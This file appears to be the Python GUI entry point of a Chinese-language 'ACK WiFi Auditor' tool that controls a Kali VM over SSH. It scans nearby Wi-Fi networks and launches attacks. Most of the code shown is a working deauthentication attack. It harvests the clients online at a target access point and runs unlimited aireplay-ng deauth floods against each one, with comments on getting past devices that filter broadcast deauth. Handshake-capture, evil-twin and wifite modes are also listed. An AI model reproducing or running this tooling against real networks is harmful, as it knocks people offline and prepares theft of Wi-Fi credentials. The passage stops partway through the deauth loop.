"""
ACK WiFi Auditor - GUI 入口
现代浅色窗口界面，复用原有 SSH/攻击逻辑
所有耗时操作放后台线程，前端轮询进度，不卡窗口
"""
import webview
import sys
import os
import threading
import re

# === 关键：windowed 打包后无控制台，core 模块大量 print() 会崩 ===
# 把 stdout/stderr 重定向到空设备，防止 print 抛 AttributeError
import io
_devnull = io.StringIO()
if sys.stdout is None:
    sys.stdout = _devnull
if sys.stderr is None:
    sys.stderr = _devnull

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import ACK_Kali_WiFi_Auditor as core

window = None
log_window = None
state_lock = threading.Lock()

task_state = {
    "connect": {"running": False, "done": False, "ok": False, "message": "", "progress": ""},
    "scan":    {"running": False, "done": False, "ok": False, "message": "", "rows": "", "progress": "", "log": ""},
    "wifite":  {"running": False, "done": False, "ok": False, "message": "", "progress": "", "log": ""},
    "deauth":  {"running": False, "done": False, "ok": False, "message": "", "progress": "", "log": ""},
    "handshake": {"running": False, "done": False, "ok": False, "message": "", "progress": "", "log": ""},
    "evil":    {"running": False, "done": False, "ok": False, "message": "", "progress": "", "log": ""},
    "grab":    {"running": False, "done": False, "ok": False, "message": "", "progress": "", "log": ""},
}
stop_flags = {"scan": False, "wifite": False, "deauth": False, "handshake": False, "evil": False, "grab": False}

# 日志队列（线程安全）
import threading as _threading
_log_lock = _threading.Lock()
_log_buffer = []  # list of "HH:MM:SS text"

# 任务互斥锁：同一时刻只能跑一个任务
active_task = {"name": "", "since": 0}
def _try_acquire(name):
    """尝试获取任务锁。成功返回 True，失败返回 False 并说明占用者"""
    import time as _t
    if active_task["name"]:
        # 检查是否超时卡死（超过 600s 自动释放）
        if _t.time() - active_task["since"] < 600:
            return active_task["name"]
    active_task["name"] = name
    active_task["since"] = _t.time()
    return None

def _release(name):
    if active_task["name"] == name:
        active_task["name"] = ""
        active_task["since"] = 0


def set_state(key, **kw):
    with state_lock:
        task_state[key].update(kw)


def get_state(key):
    with state_lock:
        return dict(task_state[key])


class Api:
    def minimize(self):
        if window: window.minimize()

    def close(self):
        if window: window.destroy()

    # ---- 连接 ----
    def connect_kali_auto(self):
        if task_state["connect"]["running"]:
            return "already"
        set_state("connect", running=True, done=False, ok=False, message="", progress="正在启动探测线程...")

        def worker():
            try:
                set_state("connect", progress="正在识别本机 VMware 网段...")
                import io
                from contextlib import redirect_stdout
                buf = io.StringIO()
                with redirect_stdout(buf):
                    host = core.discover_kali_host()
                if not host:
                    set_state("connect", running=False, done=True, ok=False,
                              message="自动探测失败：网段内没找到开 22 端口的 Kali。\n可尝试手动输入地址。",
                              progress="探测完成")
                    return
                set_state("connect", progress=f"发现 Kali：{host}，正在 SSH 登录...")
                ok, info = core.gui_connect(host)
                if ok:
                    # 连接成功后自动跑环境诊断，把结果推到日志（定位版本差异问题）
                    diag = ""
                    try:
                        set_state("connect", progress=f"已连接 {host}，正在诊断 Kali 环境...")
                        diag = core.diagnose_kali()
                        for line in diag.splitlines():
                            self.push_log(line)
                    except Exception as de:
                        diag = f"诊断异常：{de}"
                    set_state("connect", running=False, done=True, ok=True,
                              message=f"[成功] 已连接 {host}\n{info}\n\n--- 环境诊断 ---\n{diag}",
                              progress="连接成功")
                else:
                    set_state("connect", running=False, done=True, ok=False,
                              message=f"SSH 登录失败（{host}）：{info}", progress="登录失败")
            except Exception as e:
                set_state("connect", running=False, done=True, ok=False, message=f"异常：{e}", progress="出错")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def connect_kali_manual(self, ip):
        if task_state["connect"]["running"]:
            return "already"
        ip = (ip or "").strip()
        if not ip:
            return "empty"
        set_state("connect", running=True, done=False, ok=False, message="", progress=f"正在连接 {ip}...")

        def worker():
            try:
                ok, info = core.gui_connect(ip)
                if ok:
                    diag = ""
                    try:
                        set_state("connect", progress=f"已连接 {ip}，正在诊断 Kali 环境...")
                        diag = core.diagnose_kali()
                        for line in diag.splitlines():
                            self.push_log(line)
                    except Exception as de:
                        diag = f"诊断异常：{de}"
                    set_state("connect", running=False, done=True, ok=True,
                              message=f"[成功] 已连接 {ip}\n{info}\n\n--- 环境诊断 ---\n{diag}",
                              progress="连接成功")
                else:
                    set_state("connect", running=False, done=True, ok=False,
                              message=f"连接失败：{ip}\n{info}", progress="连接失败")
            except Exception as e:
                set_state("connect", running=False, done=True, ok=False, message=f"异常：{e}", progress="出错")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def get_connect_state(self):
        s = get_state("connect")
        s["connected"] = core.ssh_connected
        return s

    def disconnect_kali(self):
        core.disconnect_kali()
        set_state("connect", running=False, done=False, ok=False, message="已断开", progress="")
        return "ok"

    # ---- 扫描 ----
    @staticmethod
    def _render_scan_rows(nets):
        """把 wifi_networks 列表渲染成表格行 HTML（供实时流式刷新）"""
        rows = ""
        for n in nets:
            ssid = (n.get('ssid') or '').replace('"', '&quot;').replace("'", "\\'")
            bssid = (n.get('bssid') or '').replace('"', '&quot;')
            ch = n.get('channel', '')
            clients = n.get('clients', '0')
            # 客户端数 >0 时高亮绿色
            client_style = 'color:var(--green);font-weight:600' if str(clients) != '0' else 'color:var(--text-3)'
            rows += (
                f"<tr style='cursor:pointer' onclick='pickTarget(\"{ssid}\",\"{bssid}\",\"{ch}\")'>"
                f"<td onclick='event.stopPropagation()'><input type='checkbox' class='row-check' value='{bssid}'></td>"
                f"<td>{n.get('ssid','')}</td>"
                f"<td>{n.get('band','')}</td>"
                f"<td>{ch}</td>"
                f"<td>{n.get('signal','')}</td>"
                f"<td>{n.get('security','')}</td>"
                f"<td style='{client_style}'>{clients}</td></tr>"
            )
        return rows

    def scan_wifi(self, mode="passive_low", duration=60):
        if task_state["scan"]["running"]:
            return "already"
        if not core.ssh_connected:
            return "not_connected"
        # 任务互斥
        occupied = _try_acquire("scan")
        if occupied:
            return f"busy:{occupied}"
        mode_name = {"passive_low": "被动低频(2.4G+低5G)", "passive_high": "被动高频(149-165)",
                     "active_low": "主动低频(2.4G+低5G)", "active_high": "主动高频(149-165)"}.get(mode, mode)
        set_state("scan", running=True, done=False, ok=False, message="", rows="",
                  progress=f"{mode_name}：正在检测网卡并开启监听...")

        def worker():
            try:
                # 步骤1：确保网卡+监听（带诊断反馈）
                set_state("scan", progress=f"{mode_name}：检测 USB 网卡...")
                ok = core.ensure_adapter_and_monitor()
                if not ok:
                    set_state("scan", running=False, done=True, ok=False,
                              message="监听网卡未就绪。请确认 Kali 已插好 USB 网卡（如 RTL8812AU），并在 CLI 版跑过一次扫描。",
                              progress="网卡失败")
                    return
                mon = core.monitor_interface or "?"
                set_state("scan", progress=f"{mode_name}：网卡 {mon} 已就绪，验证监听模式...")

                # 步骤1.5：诊断 - 验证网卡确实在监听模式（CLI 能扫，GUI 不能的最大嫌疑）
                try:
                    _, iw_out, _ = core.execute_remote(f"iw dev {mon} info 2>&1", timeout=10)
                    if "type monitor" not in (iw_out or ""):
                        # 网卡不在监听模式，尝试强制切换
                        set_state("scan", progress=f"{mode_name}：网卡 {mon} 不在监听模式，强制切换...")
                        core.execute_remote(f"sudo airmon-ng start {mon} 2>&1", True, timeout=30)
                        _, iw_out2, _ = core.execute_remote(f"iw dev {mon} info 2>&1", timeout=10)
                        if "type monitor" not in (iw_out2 or ""):
                            set_state("scan", running=False, done=True, ok=False,
                                      message=f"网卡 {mon} 无法进入监听模式。\niw dev 输出：\n{iw_out or ''}\n\n请在 Kali 终端手动执行：sudo airmon-ng check kill && sudo airmon-ng start {mon}",
                                      progress="监听模式失败")
                            return
                except Exception as e:
                    set_state("scan", running=False, done=True, ok=False,
                              message=f"验证监听模式异常：{e}", progress="验证失败")
                    return

                # 步骤1.6：网卡活性自检（关键坑：RT5572 切频段后半死，type monitor 正常但收不到帧）
                #   跑 4 秒 airodump 被动扫，0 AP 就判定网卡假死，自动重载驱动 + 重新开监听。
                set_state("scan", progress=f"{mode_name}：自检网卡活性（4 秒）...")
                try:
                    core.execute_remote("pkill -9 -f airodump-ng 2>/dev/null; sleep 1", True, timeout=10)
                    core.execute_remote(f"rm -f {core.WORK_DIR}/_probe-*.csv", True, timeout=10)
                    core.execute_remote(f"iw dev {mon} set channel 1 2>&1", True, timeout=10)
                    core.execute_remote(
                        f"cd {core.WORK_DIR} && timeout -s INT 4 airodump-ng -w _probe --output-format csv {mon} > /dev/null 2>&1",
                        True, timeout=12)
                    __import__('time').sleep(1)
                    _, probe_csv, _ = core.execute_remote(
                        f"cat {core.WORK_DIR}/_probe-01.csv 2>/dev/null | grep -cE '^[0-9A-Fa-f:]{{17}},' || echo 0",
                        timeout=8)
                    probe_count = 0
                    m = re.search(r'\d+', probe_csv or '')
                    if m:
                        probe_count = int(m.group(0))
                    self.push_log(f"[扫描] 网卡活性自检: 4s 捕获 {probe_count} 个 AP")
                    if probe_count == 0:
                        self.push_log("[扫描] 网卡假死，自动重载驱动并重新开启监听...")
                        set_state("scan", progress=f"{mode_name}：网卡假死，重载驱动...")
                        # 自动检测驱动名，rmmod+modprobe
                        _, drv, _ = core.execute_remote(
                            f"readlink /sys/class/net/{mon}/device/driver 2>/dev/null | xargs basename 2>/dev/null",
                            timeout=8)
                        drv = (drv or "").strip()
                        if drv:
                            core.execute_remote(
                                f"rmmod {drv} 2>/dev/null; modprobe {drv} 2>&1", True, timeout=30)
                        else:
                            core.execute_remote(
                                "for m in rt2800usb 8812au 8821au mt7601u ath9k_htc brcmfmac; do "
                                "rmmod $m 2>/dev/null; modprobe $m 2>/dev/null; done",
                                True, timeout=30)
                        __import__('time').sleep(5)
                        # 重新开监听
                        core.execute_remote("airmon-ng check kill 2>/dev/null; systemctl stop NetworkManager wpa_supplicant 2>/dev/null", True, timeout=15)
                        core.monitor_interface = None
                        if not core.ensure_adapter_and_monitor():
                            set_state("scan", running=False, done=True, ok=False,
                                      message="网卡假死重载后无法重新开启监听。请在 Kali 手动执行: sudo airmon-ng check kill && sudo airmon-ng start wlan0",
                                      progress="重载后开监听失败")
                            return
                        mon = core.monitor_interface or mon
                        self.push_log(f"[扫描] 驱动重载完成，新监听网卡: {mon}")
                except Exception as e:
                    self.push_log(f"[扫描] 网卡活性自检异常（继续尝试扫描）: {e}")

                set_state("scan", progress=f"{mode_name}：网卡 {mon} 已就绪，开始扫描...")

                # 步骤2：扫描（被动=airodump-ng，主动=iw dev scan）
                import time as _time
                CHANNELS_HIGH_5G = "149,153,157,161,165"
                is_active = mode.startswith("active")
                is_high = mode.endswith("high")

                if is_active:
                    # === 主动扫描：退出监听 -> 重载驱动 -> iw dev scan -> 恢复监听 ===
                    # 关键坑：RT5572(rt2800usb) airmon-ng stop 后 wlan0 是半死接口，
                    #   ip link up 报 No such device / Network is down。
                    #   解法：rmmod+modprobe 重载驱动，得到干净的 managed wlan0，即可 iw scan。
                    try:
                        duration = max(10, min(300, int(duration)))
                    except Exception:
                        duration = 30
                    set_state("scan", progress=f"{mode_name}：临时退出监听，主动探测...")
                    _, phy_if, _ = core.execute_remote(f"iw dev {mon} info 2>&1 | grep -o 'wlan[0-9]' | head -1", timeout=5)
                    phy_if = (phy_if or "").strip() or "wlan0"
                    # 1) 退出监听
                    core.execute_remote(f"sudo -S airmon-ng stop {mon} 2>/dev/null", True, timeout=15)
                    __import__('time').sleep(2)
                    core.monitor_interface = None
                    core.execute_remote("systemctl stop NetworkManager wpa_supplicant 2>/dev/null", True, timeout=10)
                    # 2) 重载无线驱动模块，让 managed 接口干净可用
                    #    自动检测驱动名，不硬编码（兼容 RT5572/rt2800usb、RTL8812AU/8812au 等）
                    _, drv, _ = core.execute_remote(
                        f"readlink /sys/class/net/{mon}/device/driver 2>/dev/null | xargs basename 2>/dev/null",
                        timeout=8)
                    drv = (drv or "").strip()
                    self.push_log(f"[扫描] 网卡驱动: {drv or '(未知)'}")
                    if drv:
                        core.execute_remote(
                            f"rmmod {drv} 2>/dev/null; modprobe {drv} 2>&1",
                            True, timeout=30)
                    else:
                        # 兜底：常见驱动都试一遍
                        core.execute_remote(
                            "for m in rt2800usb 8812au 8821au mt7601u ath9k_htc brcmfmac; do "
                            "rmmod $m 2>/dev/null; modprobe $m 2>/dev/null; done",
                            True, timeout=30)
                    __import__('time').sleep(4)
                    # 3) 回读 wlan0 是否出现
                    _, wlan_check, _ = core.execute_remote(f"iw dev {phy_if} info 2>&1 | head -1; ip -br link show {phy_if} 2>&1", timeout=8)
                    self.push_log(f"[扫描] {phy_if} 状态: {(wlan_check or '').strip()!r}")
                    # 4) 拉起（NO-CARRIER 不影响 scan）
                    core.execute_remote(f"ip link set {phy_if} up 2>&1", True, timeout=10)
                    __import__('time').sleep(2)
                    # 5) 主动 scan
                    set_state("scan", progress=f"{mode_name}：sudo iw dev {phy_if} scan 主动探测中...")
                    _, iw_out, _ = core.execute_remote(f"sudo -S iw dev {phy_if} scan 2>&1", True, timeout=60)
                    out_lines = len((iw_out or "").splitlines())
                    self.push_log(f"[扫描] iw scan 输出 {out_lines} 行: {(iw_out or '')[:200]!r}")
                    fresh = core.parse_iw_scan(iw_out or "")
                    if is_high and fresh:
                        fresh = [n for n in fresh if str(n.get("channel", "")) in ("149", "153", "157", "161", "165")]
                    self.push_log(f"[扫描] 解析到 {len(fresh)} 个网络")
                    if fresh:
                        existing = {n["bssid"]: n for n in core.wifi_networks}
                        for item in fresh:
                            if item["bssid"] not in existing:
                                core.wifi_networks.append(item)
                                existing[item["bssid"]] = item
                    # 恢复监听
                    set_state("scan", progress=f"{mode_name}：恢复监听模式...")
                    core.execute_remote("airmon-ng check kill 2>/dev/null; systemctl stop NetworkManager wpa_supplicant 2>/dev/null", True, timeout=15)
                    __import__('time').sleep(2)
                    ok = core.ensure_adapter_and_monitor()
                    if not ok:
                        set_state("scan", running=False, done=True, ok=False,
                                  message=f"主动扫描完成但恢复监听失败。本次{len(fresh)}个，累计{len(core.wifi_networks)}个。请在Kali手动: sudo airmon-ng start {phy_if}",
                                  progress="恢复监听失败")
                        return
                    count = len(core.wifi_networks)
                    set_state("scan", running=False, done=True, ok=True,
                              message=f"主动扫描完成，本次{len(fresh)}个，合并后共{count}个。",
                              progress=f"完成 共{count}个")
                    self.push_log(f"[扫描] 主动{'高频' if is_high else '低频'} 完成: 本次{len(fresh)}个, 累计{count}个")
                    return

                # === 被动扫描：airodump-ng ===
                if is_high:
                    band_arg = f"-c {CHANNELS_HIGH_5G}"
                    band_label = "被动高频(149-165)"
                else:
                    band_arg = "--band abg"
                    band_label = "被动低频(2.4G+低5G)"
                # 用用户传入的时长，限制在 10-300 秒
                try:
                    duration = max(10, min(300, int(duration)))
                except Exception:
                    duration = 60

                set_state("scan", progress=f"{mode_name}：扫描 {band_label} ({duration}s)...")
                prefix = f"{core.WORK_DIR}/scan"
                core.execute_remote("pkill -9 -f airodump-ng 2>/dev/null; sleep 1", True, timeout=15)
                core.execute_remote(f"rm -f {prefix}-*.csv {prefix}-*.cap", True, timeout=20)
                # 关键：kill NetworkManager，否则抢信道
                core.execute_remote("airmon-ng check kill 2>/dev/null; systemctl stop NetworkManager wpa_supplicant 2>/dev/null", True, timeout=15)
                __import__('time').sleep(2)
                # 重置信道到 1
                core.execute_remote(f"iw dev {mon} set channel 1 2>&1", True, timeout=10)
                __import__('time').sleep(1)

                cmd = (f"cd {core.WORK_DIR} && timeout -s INT {duration} "
                       f"airodump-ng {band_arg} --write-interval 5 --output-format csv "
                       f"-w scan {mon}")
                log_file = f"{core.WORK_DIR}/logs/scan_airodump.log"
                wrapped = f"nohup bash -c \"{cmd}\" > {log_file} 2>&1 &"
                core.execute_remote(wrapped, True, timeout=15)
                __import__('time').sleep(3)

                _, ps_check, _ = core.execute_remote("pgrep -f airodump-ng | head -1", timeout=5)
                if not ps_check.strip():
                    _, err_log, _ = core.execute_remote(f"cat {log_file} 2>&1", timeout=5)
                    set_state("scan", running=False, done=True, ok=False,
                              message=f"airodump-ng 启动失败。\n\n--- 日志 ---\n{err_log or '(空)'}",
                              progress="启动失败")
                    return

                start_time = _time.time()
                while True:
                    if stop_flags.get("scan"):
                        break
                    elapsed = int(_time.time() - start_time)
                    if elapsed >= duration:
                        break
                    _, all_csv, _ = core.execute_remote(f"cat {prefix}-*.csv 2>/dev/null", timeout=10)
                    if all_csv:
                        fresh = core.parse_airodump_csv(all_csv)
                        if fresh:
                            for item in fresh:
                                item["clients"] = str(core.count_clients(all_csv, item["bssid"]))
                            existing = {n["bssid"]: n for n in core.wifi_networks}
                            for item in fresh:
                                if item["bssid"] in existing:
                                    existing[item["bssid"]]["clients"] = item["clients"]
                                    existing[item["bssid"]]["signal"] = item["signal"]
                                else:
                                    core.wifi_networks.append(item)
                                    existing[item["bssid"]] = item
                    count = len(core.wifi_networks)
                    set_state("scan", progress=f"{mode_name}：{band_label} 已发现 {count} 个... ({elapsed}s/{duration}s)")
                    _time.sleep(3)

                core.execute_remote("pkill -f airodump-ng", True, timeout=10)

                _, all_csv, _ = core.execute_remote(f"cat {prefix}-*.csv 2>/dev/null", timeout=15)
                fresh = core.parse_airodump_csv(all_csv or "")
                if fresh:
                    for item in fresh:
                        item["clients"] = str(core.count_clients(all_csv or "", item["bssid"]))
                    existing = {n["bssid"]: n for n in core.wifi_networks}
                    for item in fresh:
                        if item["bssid"] in existing:
                            existing[item["bssid"]]["clients"] = item["clients"]
                            existing[item["bssid"]]["signal"] = item["signal"]
                        else:
                            core.wifi_networks.append(item)
                            existing[item["bssid"]] = item

                # 诊断日志：扫到哪些信道
                try:
                    if fresh:
                        chans = sorted(set(int(n.get("channel", 0)) for n in fresh if str(n.get("channel", "")).isdigit()))
                        self.push_log(f"[扫描] {band_label} 完成: 信道{chans}, 本次{len(fresh)}个, 累计{len(core.wifi_networks)}个")
                except Exception:
                    pass

                # 所有轮次完成（不再自动补抓，改成用户手动点按钮）
                nets = list(core.wifi_networks)

                # 步骤2.5：诊断 - 如果扫到 0 个
                if not nets:
                    try:
                        _, ls_out, _ = core.execute_remote(f"ls -la {core.WORK_DIR}/scan-* 2>&1", timeout=10)
                        _, head_csv, _ = core.execute_remote(f"head -30 {core.WORK_DIR}/scan-01.csv 2>&1", timeout=10)
                        # 关键：读 airodump-ng 运行日志，看网卡实际状态/报错
                        _, airodump_log, _ = core.execute_remote(f"cat {core.WORK_DIR}/logs/scan_airodump.log 2>&1 | tail -30", timeout=10)
                        # 网卡实际状态
                        _, iw_info, _ = core.execute_remote(f"iw dev {mon} info 2>&1", timeout=10)
                        # 网卡支持的信道列表（判断是不是只支持 2.4G）
                        _, freq_info, _ = core.execute_remote(f"iw dev {mon} info 2>&1; i list 2>/dev/null | head -5", timeout=10)
                        diag = "=== 诊断信息 ===\n"
                        diag += f"网卡: {mon}  频段: {band_list}  时长: {duration}s/轮\n\n"
                        diag += f"--- 网卡实际状态 (iw dev info) ---\n{iw_info or '(空)'}\n\n"
                        diag += f"--- CSV 文件列表 ---\n{ls_out or '(空)'}\n\n"
                        diag += f"--- scan-01.csv 前30行 ---\n{head_csv or '(空)'}\n\n"
                        diag += f"--- airodump-ng 运行日志 (tail 30) ---\n{airodump_log or '(空)'}\n"
                        set_state("scan", running=False, done=True, ok=False,
                                  message=f"扫描完成但未发现任何 Wi-Fi。\n\n{diag}",
                                  progress="0 个网络")
                        return
                    except Exception:
                        pass

                # 步骤3：收尾渲染
                rows = self._render_scan_rows(nets)
                set_state("scan", running=False, done=True, ok=True,
                          rows=rows, progress=f"扫描完成，共 {len(nets)} 个网络")
            except Exception as e:
                import traceback
                tb = traceback.format_exc()
                set_state("scan", running=False, done=True, ok=False,
                          message=f"扫描异常：{e}\n\n{tb[-500:]}", progress="出错")
            finally:
                _release("scan")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def get_scan_state(self):
        """返回扫描状态 + 当前 wifi_networks 快照，前端据此做流式渲染"""
        s = get_state("scan")
        try:
            # running 中也把当前已采集的列表实时返回，前端边扫边渲染
            nets = list(core.wifi_networks or [])
        except Exception:
            nets = []
        s["live_rows"] = self._render_scan_rows(nets)
        s["live_count"] = len(nets)
        return s

    def stop_scan(self):
        """优雅停止扫描：标记 flag，worker 结束后输出已采集数据"""
        stop_flags["scan"] = True
        return "stopping"

    # ---- 攻击：deauth 踢设备 ----
    def start_deauth(self, bssid, channel, client_mac="", duration=0):
        """启动 deauth 攻击。duration=0 表示持续直到手动停止。"""
        if not core.ssh_connected:
            return "not_connected"
        if not core.monitor_interface:
            return "no_monitor"
        occupied = _try_acquire("deauth")
        if occupied:
            return f"busy:{occupied}"

        set_state("deauth", running=True, done=False, ok=False, message="", progress="启动 deauth...",
                  log="")
        stop_flags["deauth"] = False

        def worker():
            try:
                # /tmp 在 Kali 重启后会清空，先确保工作目录存在
                core.ensure_work_dir()

                mon = core.monitor_interface
                # ===== 步骤 1：锁信道（带回读校验 + 重试）=====
                set_state("deauth", progress=f"正在锁定信道 {channel}...")
                if not core.lock_channel(channel, verify=True, retries=3):
                    set_state("deauth", running=False, done=True, ok=False,
                              message=f"无法把网卡锁定到信道 {channel}。\n\n"
                                      f"网卡: {mon}\n"
                                      f"该网卡可能不支持此信道（例如 5G 信道），"
                                      f"或驱动拒绝切换信道。\n\n"
                                      f"请在 Kali 终端确认：\n"
                                      f"  iw dev {mon} set channel {channel}\n"
                                      f"  iw dev {mon} info | grep channel",
                              progress="锁信道失败")
                    return

                set_state("deauth", progress=f"信道 {channel} 已锁定，启动 aireplay-ng 持续 deauth...")

                # ===== 步骤 1.5：网卡活性自检（关键坑：RT5572 切频段后半死，aireplay 收不到 beacon 白等）=====
                #   跑 4 秒 airodump 被动扫该信道，0 AP 就判定网卡假死，自动重载驱动 + 重开监听。
                try:
                    core.execute_remote("pkill -9 -f airodump-ng 2>/dev/null; sleep 1", True, timeout=10)
                    core.execute_remote(f"rm -f {core.WORK_DIR}/_deprobe-*.csv", True, timeout=10)
                    core.execute_remote(f"iw dev {mon} set channel {channel} 2>&1", True, timeout=10)
                    core.execute_remote(
                        f"cd {core.WORK_DIR} && timeout -s INT 4 airodump-ng -c {channel} -w _deprobe --output-format csv {mon} > /dev/null 2>&1",
                        True, timeout=12)
                    __import__('time').sleep(1)
                    _, probe_csv, _ = core.execute_remote(
                        f"cat {core.WORK_DIR}/_deprobe-01.csv 2>/dev/null | grep -cE '^[0-9A-Fa-f:]{{17}},' || echo 0",
                        timeout=8)
                    probe_count = 0
                    m = re.search(r'\d+', probe_csv or '')
                    if m:
                        probe_count = int(m.group(0))
                    self.push_log(f"[deauth] 网卡活性自检: 4s 捕获 {probe_count} 个 AP")
                    if probe_count == 0:
                        self.push_log("[deauth] 网卡假死，自动重载驱动并重新开启监听...")
                        set_state("deauth", progress=f"网卡假死，重载驱动...")
                        _, drv, _ = core.execute_remote(
                            f"readlink /sys/class/net/{mon}/device/driver 2>/dev/null | xargs basename 2>/dev/null",
                            timeout=8)
                        drv = (drv or "").strip()
                        if drv:
                            core.execute_remote(
                                f"rmmod {drv} 2>/dev/null; modprobe {drv} 2>&1", True, timeout=30)
                        else:
                            core.execute_remote(
                                "for m in rt2800usb 8812au 8821au mt7601u ath9k_htc brcmfmac; do "
                                "rmmod $m 2>/dev/null; modprobe $m 2>/dev/null; done",
                                True, timeout=30)
                        __import__('time').sleep(5)
                        core.execute_remote("airmon-ng check kill 2>/dev/null; systemctl stop NetworkManager wpa_supplicant 2>/dev/null", True, timeout=15)
                        core.monitor_interface = None
                        if not core.ensure_adapter_and_monitor():
                            set_state("deauth", running=False, done=True, ok=False,
                                      message="网卡假死重载后无法重新开启监听。请在 Kali 手动执行: sudo airmon-ng check kill && sudo airmon-ng start wlan0",
                                      progress="重载后开监听失败")
                            return
                        mon = core.monitor_interface or mon
                        # 重锁信道
                        core.lock_channel(channel, verify=True, retries=3)
                        self.push_log(f"[deauth] 驱动重载完成，新监听网卡: {mon}")
                except Exception as e:
                    self.push_log(f"[deauth] 网卡活性自检异常（继续尝试发包）: {e}")

                # 构造 aireplay-ng 命令
                # --deauth 0 = 无限发（踢设备的关键，之前发1个帧根本踢不下去）
                # 关键：现代手机/笔记本默认过滤"广播 deauth"，必须定向到具体客户端才踢得掉。
                #   所以 client_mac 留空时，先抓 8 秒该 AP 的在线客户端列表，对每个定向发；
                #   抓不到客户端才退回广播（老设备/无 PMF 的环境广播也能踢）。
                if not client_mac:
                    set_state("deauth", progress="deauth：抓在线客户端（8s）...")
                    # 自己抓客户端，不依赖 core.selected_network（GUI 里可能没设）
                    _, cli_csv, _ = core.execute_remote(
                        f"airodump-ng -c {channel} --bssid {bssid} "
                        f"--output-format csv -w {core.WORK_DIR}/decli "
                        f"--write-interval 1 {mon} & "
                        f"PID=$!; sleep 8; kill $PID 2>/dev/null; wait $PID 2>/dev/null; "
                        f"cat {core.WORK_DIR}/decli-01.csv 2>/dev/null; "
                        f"rm -f {core.WORK_DIR}/decli-*",
                        True, timeout=25)
                    online_clients = []
                    in_station = False
                    for raw in (cli_csv or "").splitlines():
                        line = raw.strip()
                        if line.startswith("Station MAC"):
                            in_station = True; continue
                        if not in_station or not line:
                            continue
                        parts = [p.strip() for p in line.split(",")]
                        if len(parts) >= 6 and parts[5].upper() == bssid.upper():
                            online_clients.append(parts[0])
                    self.push_log(f"[deauth] 在线客户端: {online_clients or '(无)'}")
                    targets = online_clients if online_clients else []
                else:
                    targets = [client_mac]

                if targets:
                    # 定向 deauth：--deauth 0 无限发，不重启 aireplay-ng（重启会重新等 beacon）
                    target_list = " ".join(targets)
                    self.push_log(f"[deauth] 定向目标: {target_list}")
                    if len(targets) == 1:
                        # 单客户端：直接无限定向发
                        aireplay_cmd = f"aireplay-ng --deauth 0 -a {bssid} -c {targets[0]} {mon}"
                    else:
                        # 多客户端：并行多个 aireplay-ng 实例，各定向一个
                        cmds = [f"aireplay-ng --deauth 0 -a {bssid} -c {c} {mon}" for c in targets]
                        aireplay_cmd = " & ".join(cmds) + " &"
                else:
                    # 没抓到客户端帧（手机静默省电时常见），仍发广播 deauth 给 AP
                    # aireplay-ng 对 AP 发 deauth 会踢掉所有关联客户端
                    self.push_log(f"[deauth] 未抓到客户端帧，发广播 deauth（对 AP）")
                    aireplay_cmd = f"aireplay-ng --deauth 0 -a {bssid} {mon}"

                # 先清掉残留
                core.execute_remote("pkill -9 -f aireplay-ng 2>/dev/null; sleep 1", True, timeout=10)

                # 再次确认信道锁定（aireplay-ng 需要在 AP 的信道上才能发）
                core.lock_channel(channel, verify=True, retries=2)
                # 手机热点 beacon 间歇性，锁信道后多等 3 秒让 monitor 接口稳定、尽量抓到一个 beacon 窗口
                __import__('time').sleep(3)

                # 后台启动 aireplay-ng（nohup，无限发）
                # stdbuf -oL 强制行缓冲，否则日志文件一直是空的（输出被缓冲）
                log_file = f"{core.WORK_DIR}/logs/deauth.log"
                wrapped = f"stdbuf -oL -eL nohup bash -c \"{aireplay_cmd}\" > {log_file} 2>&1 & echo PID=$!"
                rc, out, err = core.execute_remote(wrapped, True, timeout=15)

                pid = ""
                for line in (out or "").splitlines():
                    if "PID=" in line:
                        pid = line.split("=")[-1].strip()
                        break
                if not pid:
                    _, pgrep_out, _ = core.execute_remote("pgrep -f aireplay-ng | head -1", timeout=5)
                    pid = (pgrep_out or "").strip().splitlines()[-1].strip() if pgrep_out.strip() else ""

                if not pid.isdigit():
                    _, err_log, _ = core.execute_remote(f"cat {log_file} 2>&1", timeout=5)
                    set_state("deauth", running=False, done=True, ok=False,
                              message=f"启动 aireplay-ng 失败。\n\n--- 日志 ---\n{err_log or err or out}",
                              progress="启动失败")
                    return

                # ===== 步骤 2：等首帧真正发出（而不是只等进程启动）=====
                # aireplay-ng 拿不到目标信标时会一直打印 "Waiting for beacon frame"，
                # 既不报错也不发包。原程序把这个状态显示成"持续发包中"，
                # 于是出现"显示踢了但设备不掉线"的假成功。
                set_state("deauth", progress=f"deauth 启动中 (PID {pid})，等待发出第一个反认证帧...")
                first_frame_ok = False
                full_log = ""
                for _ in range(40):  # 最多等 40 秒（手机热点 beacon 间歇，留足窗口）
                    if stop_flags.get("deauth"):
                        break
                    __import__('time').sleep(1)
                    _, full_log, _ = core.execute_remote(f"cat {log_file} 2>&1", timeout=5)
                    full_log = (full_log or "").strip()

                    # 日志出现 Sending ... DeAuth 才说明真的在发包（aireplay-ng 实际输出 "Sending 64 directed DeAuth"）
                    if re.search(r"Sending.*DeAuth", full_log, re.IGNORECASE):
                        first_frame_ok = True
                        break

                    low = full_log.lower()
                    if any(kw in low for kw in [
                        "no such bssid available", "injection might be broken",
                        "no such device", "are you root", "operation not permitted",
                        "couldn't find ap", "cannot find ap"
                    ]):
                        break

                if not first_frame_ok:
                    core.execute_remote(f"kill {pid} 2>/dev/null; pkill -9 -f aireplay-ng 2>/dev/null", True, timeout=10)
                    low = full_log.lower()
                    if "waiting for beacon frame" in low or "no such bssid" in low:
                        reason = ("aireplay-ng 一直在等待目标 AP 的信标，没有发出任何反认证帧。\n"
                                  "最常见原因：目标 AP 实际不在信道 " + str(channel) +
                                  "，或信号太弱 / AP 已关机。")
                    elif "injection might be broken" in low:
                        reason = "网卡注入失败（aireplay-ng 判定 injection might be broken）。"
                    else:
                        reason = "aireplay-ng 未报告发出任何反认证帧。"
                    set_state("deauth", running=False, done=True, ok=False,
                              message=f"deauth 未能生效：{reason}\n\n"
                                      f"目标AP: {bssid}\n信道: {channel}\n网卡: {mon}\n\n"
                                      f"--- aireplay-ng 日志 ---\n{full_log or '(空)'}",
                              progress="未发出反认证帧")
                    return

                set_state("deauth", progress=f"已确认发出反认证帧 (PID {pid})，持续发包中...")

                # 轮询状态，等停止
                start_time = __import__('time').time()
                while not stop_flags.get("deauth"):
                    if duration and (__import__('time').time() - start_time) >= duration:
                        break
                    elapsed = int(__import__('time').time() - start_time)
                    # 每 3 秒读一次日志，统计真实发送帧数
